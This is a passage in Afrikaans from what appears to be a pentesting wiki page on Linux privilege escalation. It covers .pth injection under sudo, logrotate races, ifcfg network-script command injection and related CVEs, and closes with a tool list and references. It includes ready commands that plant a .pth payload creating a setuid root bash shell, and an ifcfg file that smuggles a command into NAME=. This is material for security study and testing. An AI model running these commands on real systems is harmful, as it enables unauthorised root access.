Dit lei tot ’n voorregteverhoging wanneer ’n Python-program wat met sudo toegelaat word of andersins bevoorreg is, `site.addsitedir()` op ’n gids aanroep wat skryfbaar is vir die huidige gebruiker of een van hul groepe. Die kode in die `.pth`-lêer loop terwyl die bevoorregte program sy invoerpad opstel, voordat sy normale handeling uitgevoer word.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Uitvoerbare inhoud in ’n `.pth`-lêer moet op een reël pas, maar kommapunte laat verskeie stellings toe. ’n Worteluitvoeringspad kan byvoorbeeld ’n setuid-kopie van Bash skep; roep Bash met `-p` aan sodat dit sy effektiewe ID behou.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Die `-S`-opsie deaktiveer slegs Python se outomatiese `site`-initialisering. Dit beskerm nie ’n program wat `site` uitdruklik invoer en `site.addsitedir()` aanroep nie. Verwyder gidse wat deur ’n aanvaller geskryf kan word uit bevoorregte invoerpaaie, en vereis dat die gids en sy `.pth`-lêers deur die bevoorregte administrateur besit word en slegs deur hom geskryf kan word.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Uitbuiting van logrotate

’n Bevoorregte `logrotate`-taak kan ’n lêerskryfpad tussen gebruikers skep wanneer dit werklik ’n log roteer wat onder ’n gids lê wat ’n gebruiker met minder voorregte tydens die rotasie kan vervang of herlei. ’n Skryfbare log is op sigself slegs ’n leidraad. Bevestig die presiese aktiewe reël en sy `create`-, `olddir`- en `su`-riglyne; die skeduleerder se effektiewe identiteit; skryf- en soekregte op die ouergids van die log; en of die geïnstalleerde weergawe en beleid die bestemmingsverandering toelaat. ’n Bevoorregte dop wat later loop, moet ook die gevolglike lêer laai voordat ’n skryfaksie na ’n opstartlêer tot beveluitvoering lei. Ondersoek die skedule, reël, weergawe/verpakking en padmetadata sonder om ’n rotasie te aktiveer of die wedloop te probeer.

> [!TIP]
> Moenie `3.18.0` of enige weergawestring op sigself as die grens vir uitbuitbaarheid beskou nie. [Die stroomop-veranderingslogboek](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) teken verharding teen gidse en simboliese skakels in verskeie weergawes aan, en verspreidings kan regstellings terugporteer. Die [stroomop-handleiding](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) beveel `su` aan wanneer wortel logs roteer in gidse wat deur nie-bevoorregte gebruikers beheer word; verifieer die effektiewe reël en die werklike gedrag.

Meer besonderhede oor die kwesbaarheid is op hierdie bladsy te vind: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Jy kan hierdie kwesbaarheid met [**logrotten**](https://github.com/whotwagner/logrotten) uitbuit.

Hierdie kwesbaarheid stem baie ooreen met [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx-logboeke),** so wanneer jy agterkom dat jy logboeke kan wysig, kyk wie daardie logboeke bestuur en of jy voorregte kan eskaleer deur die logboeke met simboliese skakels te vervang.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Verwysing na kwesbaarheid:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

’n `ifcfg-*`-lêer is ’n leidraad vir ondersoek wanneer ’n gebruiker met minder voorregte dit kan skep of wysig **en** ’n netwerkaktiveringspad met hoër voorregte daardie spesifieke lêer sal lees. Bevestig die effektiewe lêer- en gidsregte, die gekose koppelvlak, die geïnstalleerde `ifup`/`ifdown`-implementering en wie dit aanroep. ’n Lêer wat skryfbaar is, veroorsaak nie op sigself kode-uitvoering nie. [Red Hat se RHEL 7-netwerkgids](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) onderskei tussen verouderde netwerkskripte en NetworkManager: laasgenoemde aktiveer nie vanself eersgenoemde nie. [RHEL 8-dokumentasie](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) dat die verstek-`ifup`/`ifdown` NetworkManager gebruik, terwyl die opsionele verouderde pakket dopskrifte voorsien.

Op ’n stelsel wat werklik verouderde skripte met hoër voorregte gebruik, kan ’n ongekwoteerde `ifcfg-*`-toewysing, wat deur die dop geïnterpreteer word, soos `NAME=` ’n grens na kode-uitvoering oorskry. Verifieer die presiese ontleder, waarde en aktiveringspad; moenie aflei dat die dop die inhoud interpreteer bloot op grond van die lêernaam of NetworkManager se teenwoordigheid nie. ’n Wrapper wat met sudo toegelaat word, wat oproeperinvoer na ’n `ifcfg-*`-lêer skryf en dan die verouderde `ifup` aanroep, bied ’n afsonderlike roete oor hierdie grens, selfs wanneer die oproeper nie die lêer direk kan wysig nie.

Byvoorbeeld: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Let op die spasie tussen Network en /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd en rc.d**

Die gids `/etc/init.d` bevat **skripte** vir System V init (SysVinit), die **klassieke Linux-diensbestuurstelsel**. Dit sluit skripte in om dienste te `start`, `stop`, `restart` en soms te `reload`. Dit kan direk uitgevoer word of deur simboliese skakels in `/etc/rc?.d/`. ’n Alternatiewe pad op Redhat-stelsels is `/etc/rc.d/init.d`.

Daarenteen word `/etc/init` met **Upstart** geassosieer, ’n nuwer **diensbestuurstelsel** wat deur Ubuntu bekendgestel is en konfigurasielêers vir diensbestuurstake gebruik. Ondanks die oorgang na Upstart word SysVinit-skripte steeds saam met Upstart-konfigurasies gebruik danksy ’n versoenbaarheidslaag in Upstart.

**systemd** tree na vore as ’n moderne inisialiserings- en diensbestuurder, met gevorderde kenmerke soos die op-aanvraag-begin van daemone, outomonteerbestuur en momentopnames van stelseltoestande. Dit organiseer lêers in `/usr/lib/systemd/` vir verspreidingspakkette en `/etc/systemd/system/` vir administrateurwysigings, wat stelseladministrasie vereenvoudig.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Ander truuks

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Voorregte-eskalasie via NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Ontsnap uit beperkte doppe


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android-wortelraamwerke: misbruik van bestuurderkanaal

Android-wortelraamwerke haak gewoonlik by ’n stelseloproep in om bevoorregte kernelfunksionaliteit aan ’n gebruikersruimtebestuurder bloot te stel. Swak bestuurderstawing (bv. handtekeningkontroles wat op FD-volgorde gebaseer is, of swak wagwoordskemas) kan ’n plaaslike toepassing in staat stel om die bestuurder na te boots en worteltoegang op toestelle wat reeds gewortel is, te verkry. Lees hier meer en kry besonderhede oor die uitbuiting:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>VMware Tools-diensontdekking-LPE (CWE-426) via regex-gebaseerde exec (CVE-2025-41244)

Regex-gedrewe diensontdekking in VMware Tools/Aria Operations kan ’n binêre pad uit prosesopdragreëls haal en dit met -v in ’n bevoorregte konteks uitvoer. Permissiewe patrone (bv. met \S) kan luisterprosesse wat deur ’n aanvaller in skryfbare liggings voorberei is (bv. /tmp/httpd) pas, wat tot uitvoering as wortel lei (CWE-426: onbetroubare soekpad).<sup>[[27]](#references)</sup>

Lees hier meer en sien ’n algemene patroon wat op ander ontdekking-/moniteringstapels van toepassing is:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Kernelsekuriteitsbeskermings

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Meer hulp

[Statiese impacket-binêre lêers](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux-/Unix-nutsgoed vir voorregte-eskalasie

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Beste hulpmiddel om plaaslike Linux-vektore vir voorregteverhoging op te spoor:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(-t-opsie)\
**Enumerasie**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix-kontrole vir voorregte-eskalasie:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux-voorregkontroleerder:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Lys kernelsekuriteitskwesbaarhede in Linux en MAC op [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Metasploit:** _**multi/recon/local_exploit_suggester**_\
**Linux-uitbuitingsvoorsteller:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (fisiese toegang):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Versameling van meer skrifte**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [0xdf – HTB Planning (Crontab-UI-voorregte-eskalasie, hergebruik van zip -P-bewyse)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: vervalste .text_sig-loonvrag vir ’n cron-uitgevoerde monitor](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Vakansie-inbraakuitdaging 2025: Omgewingswag-omseiling (sudo env_keep PATH-kaping)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Basiese Linux-voorregte-eskalasie](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Linux-gids vir voorregte-eskalasie](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Aanval en verdediging: Linux-voorregte-eskalasietegnieke van 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Niemand verwag opdraguitvoering nie!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Linux-voorregte-eskalasie)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Laboratoriumoefeninge deurloop - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Wenke en truuks vir Linux-voorregte-eskalasie](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Linux-enumerasie- en voorregte-eskalasiehulpmiddel](https://github.com/rtcrowley/linux-private-i)
- [14] [Wat is ’n sok?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds)-skrywe](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Koppel aan D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [SUID-uitvoerbare lêers: Linux-voorregte-eskalasie](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo Deel 2 – Linux-voorregte-eskalasie](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Hoe om ACL’s op Linux te bestuur](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Redhat/CentOS-worteltoegang via network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Wat is systemd?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (bash-rekenkundige inspuiting via logs, volledige ketting)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash-handleiding – BASH_ENV (opstartlêer vir nie-interaktiewe gebruik)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Environment (sudo env_keep BASH_ENV → wortel)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR-simboliese skakel-voorregte-eskalasie)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup cron-kopie → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Jy noem dit, VMware verhoog dit (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Sudo-verhoging van voorregte via Chroot](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462- en CVE-2025-32463-kwesbaarhede vir sudo-verhoging van voorregte](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Geblaai](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC-bewaarplek-gidse](https://peps.python.org/pep-3147/)
- [32] [Python se importlib-dokumentasie](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit-kwessie #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/sekernavorsing](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Twiet deur @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Logging van wagwoorde op Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Besonderhede van 'n logrotate-renvoorwaarde](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10-dokumentasie – `site` en padkonfigurasielêers](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
